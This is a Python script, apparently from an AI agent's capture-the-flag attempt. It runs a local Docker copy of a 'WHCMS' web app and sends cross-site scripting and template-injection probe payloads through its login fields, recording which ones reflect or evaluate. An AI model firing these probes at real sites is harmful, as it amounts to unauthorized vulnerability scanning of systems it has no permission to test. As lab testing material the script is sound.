#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import hashlib
import http.cookiejar
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


CHAL = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "login_template_probe"
RUNTIME = OUT / "runtime"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = "whcms-codex09-login-template"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=docker_env(), timeout=timeout)


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def rel(path: Path) -> str:
    return str(path.relative_to(CHAL))


def sha256_hex(s: str) -> str:
    return hashlib.sha256(s.encode()).hexdigest()


def prepare() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for source_rel in [
        "data/whcms.sqlite",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / source_rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / source_rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute("update users set password_hash=? where username='reader'", (sha256_hex("readerpw"),))
        db.commit()
    finally:
        db.close()


def start_stack(port: int) -> subprocess.Popen:
    script = f"""
set -euo pipefail
printf '%s\\n' 'NHNC{{LOGIN_TEMPLATE_LOCAL}}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/run/whcms/whws.sock
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms
gosu whcms /app/bin/whcms-signer >/work/{rel(OUT / 'signer.stdout')} 2>/work/{rel(OUT / 'signer.stderr')} &
gosu whcms /app/bin/whws >/work/{rel(OUT / 'whws.stdout')} 2>/work/{rel(OUT / 'whws.stderr')} &
gosu whcms /app/bin/whcms-web >/work/{rel(OUT / 'web.stdout')} 2>/work/{rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"), env=docker_env())


def request(opener, url: str, method: str = "GET", body: str | None = None, headers: dict | None = None) -> dict:
    data = body.encode() if body is not None else None
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        resp = opener.open(req, timeout=6)
    except urllib.error.HTTPError as err:
        resp = err
    raw = resp.read()
    return {
        "status": getattr(resp, "code", None),
        "headers": dict(resp.headers),
        "body_len": len(raw),
        "body": raw.decode("utf-8", "replace"),
    }


def wait_ready(proc: subprocess.Popen, port: int) -> None:
    opener = urllib.request.build_opener(NoRedirect)
    deadline = time.time() + 60
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited early rc={proc.returncode}")
        try:
            res = request(opener, f"http://127.0.0.1:{port}/login")
            if res["status"] == 200:
                return
            last = res["status"]
        except Exception as exc:
            last = repr(exc)
        time.sleep(0.25)
    raise RuntimeError(f"not ready: {last}")


def classify(body: str, nonce: str) -> dict:
    raw_script = f"<script>window.{nonce}=1</script>"
    return {
        "has_nonce": nonce in body,
        "has_49": "49" in body,
        "raw_script": raw_script in body,
        "escaped_script": "&lt;script&gt;" in body or "&lt;script" in body,
        "raw_ejs": "<%= 7*7 %>" in body,
        "escaped_ejs": "&lt;%= 7*7 %&gt;" in body,
        "raw_mustache": "{{7*7}}" in body,
        "flag_marker": "LOGIN_TEMPLATE_LOCAL" in body or "NHNC{" in body,
    }


def main() -> int:
    prepare()
    port = free_port()
    proc = start_stack(port)
    base = f"http://127.0.0.1:{port}"
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPCookieProcessor(jar))
    try:
        wait_ready(proc, port)
        nonce = f"codex09login{int(time.time())}"
        payload = f"{nonce}<script>window.{nonce}=1</script>{{{{7*7}}}}<%= 7*7 %>${{7*7}}"
        cases = []
        query_fields = ["username", "password", "error", "message", "next", "return", "redirect", "template", "path"]
        for field in query_fields:
            qs = urllib.parse.urlencode({field: payload})
            cases.append({"label": f"GET field {field}", "response": request(opener, f"{base}/login?{qs}")})
        qs = urllib.parse.urlencode({"username": payload, "password": payload, "error": payload, "next": "/dashboard"})
        cases.append({"label": "GET combined reflected fields", "response": request(opener, f"{base}/login?{qs}")})
        qs = urllib.parse.urlencode({"username": "reader", "password": "readerpw"})
        cases.append({"label": "GET valid reader control", "response": request(opener, f"{base}/login?{qs}")})
        body = urllib.parse.urlencode({"username": payload, "password": payload, "error": payload})
        cases.append(
            {
                "label": "POST form reflected fields",
                "response": request(opener, f"{base}/login", method="POST", body=body, headers={"Content-Type": "application/x-www-form-urlencoded"}),
            }
        )
        for case in cases:
            body_text = case["response"].get("body", "")
            case["classify"] = classify(body_text, nonce)
            case["body_sample"] = body_text[:1200]
            case["response"].pop("body", None)
        summary = {
            "nonce": nonce,
            "port": port,
            "cases": [
                {
                    "label": c["label"],
                    "status": c["response"].get("status"),
                    "location": c["response"].get("headers", {}).get("Location"),
                    "set_cookie": c["response"].get("headers", {}).get("Set-Cookie"),
                    "classify": c["classify"],
                    "body_sample": c["body_sample"][:300],
                }
                for c in cases
            ],
            "interesting": [
                c["label"]
                for c in cases
                if c["classify"]["raw_script"] or c["classify"]["raw_ejs"] or c["classify"]["has_49"] or c["classify"]["flag_marker"]
            ],
        }
        report = {"summary": summary, "cases": cases}
        (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        run(["docker", "rm", "-f", NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.kill()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
